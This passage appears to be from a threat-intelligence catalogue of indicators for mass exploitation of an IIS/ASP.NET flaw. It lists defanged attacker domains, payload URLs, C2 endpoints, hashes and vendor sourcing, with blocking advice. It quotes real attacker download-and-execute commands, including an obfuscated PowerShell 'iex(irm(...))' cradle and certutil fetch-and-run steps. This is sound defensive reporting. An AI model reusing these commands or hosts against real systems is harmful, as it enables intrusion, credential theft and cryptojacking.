- [Field Effect (via researchers)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-09; report date 2026-12-16; roles: payload_host; relayed, confidence medium; Field Effect relays unnamed researchers (vantage not stated): NukeRAT download host; Field Effect advises looking for outbound connections to it from `w3wp.exe`. Matches Huntress's report (our reading). An attacker-unique bucket on a shared platform: block the full hostname, not `aliyuncs[.]com`.; SAME-EVENT?: Huntress (Field Effect's relay matches Huntress's report; very likely the same incident, not a second one)
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-09; report date 2026-12-12; roles: payload_host; first-hand, confidence high; Huntress (victim telemetry, several incidents): Alibaba Cloud OSS bucket host that delivered the open-source NukeRAT red-team C2 framework. An attacker-unique bucket on a shared platform: block the full hostname, not `aliyuncs[.]com`.; SAME-EVENT?: Field Effect (via researchers) (Field Effect relays unnamed researchers in wording that matches this report; very likely the same incident, not a second one)
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: payload_host; first-hand, confidence high; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): the Alibaba Cloud OSS bucket that Huntress saw deliver NukeRAT (C-04). An attacker-unique bucket on a shared platform: block the full hostname, not `aliyuncs[.]com`.

### `nemesis-relay[.]coral-86-2[.]workers[.]dev`

type: domain · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: c2; first-hand, confidence high; Acronis (endpoint telemetry; IOC table "backup relay"): backup relay of the nms cloud-credential and machine-key collector (Acronis clustering confidence: medium). Sophos lists `nc.ps1` on this host. An attacker-chosen Workers host: block the full hostname, not `workers[.]dev`.; first seen 2026-12-10

### `recorde[.]nameresolve[.]online`

type: domain

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: c2; first-hand, confidence high; Datadog IOC table (vantage not stated; the column is "Role / dynamic evidence"): "EtherHiding C2 (msedge.exe)", "Resolved HTTPS C2 endpoints"; the table maps it to the implant in general, not to each of the three hashes, so its use by all three builds is our reading. Datadog says the backdoor pulls the attacker's domain from a Polygon smart contract, which the attacker can update to point to a new domain.

### `relay[.]coral-86[.]eu[.]org`

type: domain · clusters: [C-11](clusters/C-11-nms-cloud-credential-collector.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: c2; first-hand, confidence high; Acronis (endpoint telemetry; IOC table "collector relay"): relay the nms cloud-credential and machine-key collector (Acronis clustering confidence: medium) posted stolen data to. Sophos lists `nc.ps1` on this host. eu[.]org is a free subdomain service (our note): block the full hostname.; first seen 2026-12-10

### `ssl[.]aaaaaaaa[.]cyou`

type: domain

- [Datadog](https://securitylabs.datadoghq.com/articles/nemesiis-exploitation-and-detection/); first reported 2026-12-11; report date 2026-12-11; roles: other; first-hand, confidence medium; Datadog IOC table (vantage not stated; the column is "Role / dynamic evidence"): "DNS lookup observed during `Audisrvv` NSSM miner installation" of `jer1.exe`. Its function is not stated.

### `td-pool-01[.]f1push-eino[.]workers[.]dev`

type: domain · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: c2; first-hand, confidence high; Field Effect (sample analysis): Cloudflare Workers host embedded in `nw.exe` that the tool "appears to" contact for its configuration. An attacker-unique host on a shared platform: block the full hostname, not `workers[.]dev`.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: mining_pool; first-hand, confidence high; Huntress (victim telemetry): Cloudflare Workers hostname (path `/pool`) used as the mining pool of a Rust-based third-stage dropper that delivers XMRig and talks to its C2 over WebSockets. An attacker-unique host on a shared platform: block the full hostname, not `workers[.]dev`.

### `watchtowr[.]com`

type: domain · ⚠ Do not block

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: other; first-hand, confidence low; Huntress IOC CSV, no description (vantage not stated). A security-vendor domain: the report only cites watchTowr's NemesIIS research, and Huntress does not say why the CSV lists it (our reading: likely a citation picked up with the IOCs, not attacker infrastructure). Never block it.

### `x[.]trustx[.]cc`

type: domain · clusters: [C-18](clusters/C-18-autohunt-worm.md) (medium)

- [Field Effect (via ESET)](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-15; report date 2026-12-16; roles: payload_host, c2; relayed, confidence medium; Field Effect relays ESET (Update 11 and IOC table; ESET's X post of 2026-12-14): worm distribution host serving `/sys/iis.exe` and the infection-reporting endpoint `/iispost.php` (no scheme given).

## url

### `hxxp://102.220.160[.]82/Nxploited.php`

type: url

- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: download_url; first-hand, confidence medium; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): URL written in the injected code as `"http:"&Chr(47)&Chr(47)&"102.220.160[.]82"&Chr(47)&"Nxploited.php"` (our decoding: `Chr(47)` is a slash). The file is not described; a web shell is our reading of ReversingLabs' category, and the name matches the GitHub account Nxploited, to which Sophos relates its `nx.aspx` web shells (our reading).

### `hxxp://103.142.212[.]35/up.bin`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `up.bin`, also seen as `Privcalc.dll`; the CSV gives two SHA-1 hashes for it (`65265c8a…`, added 2026-12-10; `5865b211…`, added 2026-12-11). Hosting not stated.

### `hxxp://103.163.66[.]187/static/a8f3c2.txt`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `a8f3c2.txt` (SHA-1 `dbb03a83…`). Hosting not stated.

### `hxxp://117.238.234[.]161/healthcheck.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `healthcheck.exe` (SHA-1 `a639d5c8…`). Hosting not stated.

### `hxxp://130.12.182[.]25:8080/winhost.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `winhost.exe`, which a later note calls "Monero miner related" (SHA-256 `b97191ad…`, SHA-1 `4f4ee9a8…`; the CSV does not say whether they are one file). Hosting not stated.

### `hxxp://130.94.109[.]54/i.ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10): "Referenced by x.ps1" from the same host; served `i.ps1` (SHA-1 `af94eefb…`). Hosting not stated.

### `hxxp://130.94.109[.]54/x.ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `x.ps1` (SHA-1 `71c77b71…`), which references `i.ps1` on the same host. Hosting not stated.

### `hxxp://130.94.92[.]168:18080/GodPotato-NET4.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served the public GodPotato privilege-escalation tool (SHA-1 `c0408da5…`). The tool is public, but this server is not (hosting not stated).

### `hxxp://132.243.175[.]146/hh.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `hh.exe` (SHA-1 `ed639ed4…`). The host is 12 addresses from the C-16 payload server 132.243.175[.]158; nothing else ties them (our note). Hosting not stated.

### `hxxp://132.243.175[.]158:8008/FinalNimAgent.exe`

type: url · clusters: [C-16](clusters/C-16-finalnimagent-payload-server.md) (medium)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry; long tail, not one of its eight clusters; no date or host count); IOC table "Nim implant": served a Nim implant, `FinalNimAgent.exe`, saved as `iis2.exe`. Acronis does not mention an output wrapper.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served `FinalNimAgent.exe` (SHA-256 7ae476e5512cfc5a1b8e43047ffd4e9d04b0e5d4ba80db5e1c0f3c99f655ebfe); Huntress gives no further description.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos (customer telemetry; report text and IOC CSV, row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given)): the most common payload command used `certutil` to retrieve `finalnimagent.exe` from 132.243.175[.]158:8008, save it as `iis2.exe` and run it at once; Sophos also saw `certutil` or `curl` save it as `iis2.exe` without running it; each command wrote output and errors to files named `o` and `e` in the temporary folder and appended `nemesiis-end` to the output file (the `NEMESIIS-END` output wrapper). The CSV spells the path `FinalNimAgent.exe`, the text `finalnimagent.exe`.

### `hxxp://132.243.175[.]158:8008/filebase64`

type: url · clusters: [C-16](clusters/C-16-finalnimagent-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given). Our reading: the Base64-encoded file that, per the report text, another `certutil` command retrieved from 132.243.175[.]158:8008, decoded to `conhost.exe` and ran, then deleted the encoded file.

### `hxxp://134.255.225[.]217:8082/get/IQUdpHFmpA/tesst.json`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "configuration file"): configuration file `b.bat` downloads with the netsrv payload.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served `tesst.json` (SHA-256 0d3f761873a729132988c52770e8aa379724e582bf37fc917c07e05bed1a7fa3), the miner configuration that the batch script `f` installs.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): Huntress lists this URL serving the `tesst.json` miner configuration (C-06).

### `hxxp://134.255.225[.]217:8082/get/uicaNWXeUJ/netsrv.exe`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Acronis](https://www.acronis.com/en/tru/posts/nemesiis-48-hours-in-who-is-exploiting-cve-2026-142748-and-what-they-want/); first reported 2026-12-10; report date 2026-12-10; roles: download_url; first-hand, confidence medium; Acronis (endpoint telemetry; IOC table "alternate payload download"): alternate source of the netsrv payload.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served `netsrv.exe` (SHA-256 30f1d6969e87afd2412be26dcd1bf2327345a76f718c40bddd5691f6123d28a2); Huntress says the batch script `f` installs the `netsrv` miner.

### `hxxp://140.235.39[.]236/u`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served a file `u`; the CSV gives three SHA-1 hashes for it (`51dac89e…`, added 2026-12-10; `9a9ed387…` and `84f00754…`, added 2026-12-11). Hosting not stated.

### `hxxp://143.198.171[.]155/hello.png`

type: url · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (medium)

- [Lupovis](https://www.lupovis.io/blog/nemesiis-sorry-ransomware-loader); first reported 2026-12-13; report date 2026-12-13; roles: download_url; first-hand, confidence medium; Lupovis sensor network (exploit requests its sensors received; Lupovis did not fetch the payloads): payload URL carried in a random `X-` header in 4 runs of the loader kit from 143.198.171[.]155 and 64.225.113[.]131 on 2026-12-12, 06:25 to 11:43 UTC. Going by the code, Lupovis says it is a .NET assembly exposing a class named `D` and the `.png` name is a disguise; Lupovis does not know what it delivers. Vendor spelling hxxp://143.198.171[.]155/hello.png.; first seen 2026-12-12T06:25Z; last seen 2026-12-12T11:43Z

### `hxxp://149.104.111[.]71/hit?h=<any>&u=<any>`

type: url · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high) · ⚠ pattern, not a literal value

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: c2; first-hand, confidence medium; Field Effect (analysis of the retrieved script `x`, Variant D): victim report carrying the server's computer name and account name, which gives the operator a list of compromised servers. Vendor spelling `h=<computer name>&u=<user name>`.

### `hxxp://149.104.111[.]71/nw.exe`

type: url · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-10; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (analysis of the retrieved script `x`, Variant D): second stage that `x` fetches with `Invoke-WebRequest`, falling back to `certutil.exe`, and saves as `svchost.exe` in the temporary directory.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): URL embedded in the script `x`.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): listed twice (added 2026-12-10, again 2026-12-11), no description. The TDGate payload `x` fetches in Field Effect's and Huntress's reporting (C-05).

### `hxxp://149.104.111[.]71/x`

type: url · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (high)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-09; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (victim telemetry, Variant D): script that `w3wp.exe` downloads with `Invoke-RestMethod` and runs in memory with `Invoke-Expression`, started directly with no `cmd.exe` in between; the command builds the URL with PowerShell's format operator (`'http:{0}{0}149.104.111[.]71{0}x'-f[char]47`), which keeps literal slashes out of the request.
- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served the script `x` (SHA-256 92e0ef107b8f1091b57d552075417d246cb2ece5abef48c85da58d63c4bb7bbd), which downloads `nw.exe`.
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10): listed with no note. The TDGate loader script that Field Effect and Huntress report on this server (C-05). The CSV also lists the PowerShell command `iex(irm('http:{0}{0}149.104.111[.]71{0}x'-f[char]47))`, Field Effect's Variant D command.

### `hxxp://149.104.111[.]81/nw.exe`

type: url · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (low)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10): note "Staging payload" (vantage not stated). Same file name as C-05's TDGate payload on 149.104.111[.]71, ten addresses away; no hash. C-05 low through ReversingLabs' loader command on this address (C-05's loader template with only the last octet changed): capability only, and the template was public from 2026-12-09 (Field Effect), so low (C-05 Possibly related). Hosting not stated.

### `hxxp://149.104.111[.]81/nw2.exe`

type: url · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (low)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): no description; same host as the `nw.exe` "Staging payload". Hosting not stated. C-05 low through ReversingLabs' loader command on this address (C-05 Possibly related).

### `hxxp://149.104.111[.]81/x`

type: url · clusters: [C-05](clusters/C-05-tdgate-rust-tunnel-miner.md) (low)

- [ReversingLabs](https://www.reversinglabs.com/blog/threat-researchers-notebook-what-24000-compiled-exploitation-dlls-reveal-about-nemesiis-attacks); first reported 2026-12-18; report date 2026-12-18; roles: download_url; first-hand, confidence medium; ReversingLabs (sample analysis: compiled exploitation DLLs in its file repository, compiled 2026-12-09 to 2026-12-17; victims are not identified, and ReversingLabs says some may come from researchers or honeypots): the URL that the cradle `iex(irm('http:{0}{0}149.104.111[.]81{0}x'-f[char]47))` builds with the format operator (our decoding: `{0}` is `[char]47`, a slash). ReversingLabs does not describe what it serves.

### `hxxp://149.104.83[.]63/x.ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `x.ps1` (SHA-1 `afd1e47c…`). Hosting not stated.

### `hxxp://149.56.17[.]168:8384/t/9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5/Administrator_svc.ps1`

type: url

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served `Administrator_svc.ps1` (SHA-256 1e2d3265e4b6eb47f79a5b0aa7c81e809aece78f302b328054dce44be4e11e96); the CSV's copy of this hash has a stray trailing `A`.

### `hxxp://149.56.17[.]168:8384/t/9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5/EfsRuntime.cs.gz?v=904f2ba6d5a4d7d1`

type: url

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served `EfsRuntime.cs.gz` (SHA-256 904f2ba6d5a4d7d1987170f87d21b6d8c2cb32dc17bb2a3576e168ea2fd6dbb9); the `v` parameter is the first 16 characters of that hash (our note).

### `hxxp://149.56.17[.]168:8384/t/9bafd61523102b2ea0501f3a7b56f53a547aecbee3e5d180aaa85c265ae9aef5/recovery-stage.ps1`

type: url

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served `recovery-stage.ps1` (SHA-256 1a7e72ba208a6bf250530ff5b7796fda7aa23fb7db9ddcde0f894675b48529c0).

### `hxxp://151.243.18[.]14:8000/svchoost.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `svchoost.exe` (SHA-1 `b23f94ff…`), a misspelling of `svchost.exe`. Hosting not stated.

### `hxxp://156.246.93[.]111/install.ps1`

type: url · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (low)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (victim telemetry; IOC table): the same `install.ps1` download on port 80.

### `hxxp://156.246.93[.]111:8081/install.ps1`

type: url · clusters: [C-12](clusters/C-12-c05-xmrig-installer.md) (low)

- [Field Effect](https://fieldeffect.com/blog/mass-exploitation-nemesiis-cve-2026-142748); first reported 2026-12-16; report date 2026-12-16; roles: download_url; first-hand, confidence medium; Field Effect (victim telemetry; IOC table): `install.ps1` download URL, fetched by PowerShell through a function that bypasses proxy settings, accepts compressed responses and disables certificate validation.

### `hxxp://167.172.148[.]209:80/7d7f94ffc8.ps1`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `7d7f94ffc8.ps1` (SHA-1 `7552f7aa…`). Spelled with the explicit port `:80`. Hosting not stated.

### `hxxp://180.71.194[.]241:1999/s`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): no description. The C-06 payload server; port and path as Field Effect relays from Arctic Wolf and Elastic (`/s` on ports 4999, 5999 and 9999), or Field Effect's decimal-address download port (1999).

### `hxxp://180.71.194[.]241:4999/s`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-10; report date 2026-12-12; roles: download_url; first-hand, confidence medium; Huntress IOC table and CSV (vantage not stated): served the batch script `f` (SHA-256 3759c83512fb5e5012177285393a5ddcc3b221ca426373da997d5dd7dc029adb).
- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): no description. The C-06 payload server; port and path as Field Effect relays from Arctic Wolf and Elastic (`/s` on ports 4999, 5999 and 9999), or Field Effect's decimal-address download port (1999).

### `hxxp://180.71.194[.]241:5999/s`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (high)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served two files `s` (SHA-1 `18aae133…` and `2bbd56d0…`). The C-06 payload server; Huntress lists this URL without a description.

### `hxxp://180.71.194[.]241:6999/s`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): no description. The C-06 payload server on a fifth port, not reported by other sources.

### `hxxp://180.71.194[.]241:9999/s`

type: url · clusters: [C-06](clusters/C-06-multi-port-payload-server.md) (medium)

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-11; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-11), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): no description. The C-06 payload server; port and path as Field Effect relays from Arctic Wolf and Elastic (`/s` on ports 4999, 5999 and 9999), or Field Effect's decimal-address download port (1999).

### `hxxp://182.255.88[.]100/install-1.bat`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `install-1.bat` (SHA-1 `1c285413…`). Hosting not stated.

### `hxxp://193.239.166[.]54:81/ip`

type: url

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-11; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress IOC CSV (added 2026-12-11): C2 URL used by `nms_stage.exe` (SHA-256 65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a). Vantage not stated.

### `hxxp://193.239.166[.]54:81/report`

type: url

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-11; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress IOC CSV (added 2026-12-11): C2 URL used by `nms_stage.exe` (SHA-256 65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a). Vantage not stated.

### `hxxp://193.239.166[.]54:81/report.php`

type: url

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-11; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress IOC CSV (added 2026-12-11): C2 URL used by `nms_stage.exe` (SHA-256 65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a). Vantage not stated.

### `hxxp://193.239.166[.]54:81/upsupx3.txt`

type: url

- [Huntress](https://www.huntress.com/blog/nemesiis-exploitation-iis-aspnet); first reported 2026-12-11; report date 2026-12-12; roles: c2; first-hand, confidence medium; Huntress IOC CSV (added 2026-12-11): C2 URL used by `nms_stage.exe` (SHA-256 65fd3e98119cdbbc9d47e6c521e35f3f382fadad31a3053bc019bdbf57ad687a). Vantage not stated.

### `hxxp://198.104.107[.]142:8000/SdMon.exe`

type: url

- [Sophos](https://www.sophos.com/en-us/blog/nemesiis-exploitation-targets-asp-net-machine-keys); first reported 2026-12-10; report date 2026-12-11; roles: download_url; first-hand, confidence medium; Sophos IOC CSV (sophoslabs/IoCs, added 2026-12-10), row note "From Sophos telemetry" (Sophos customer telemetry; no date, host count or activity given): served `SdMon.exe` (SHA-1 `cd6ef871…`). Hosting not stated.

### `hxxp://198.211.104[.]54/data.js`

type: url · clusters: [C-01](clusters/C-01-sorry-loader-kit.md) (high)

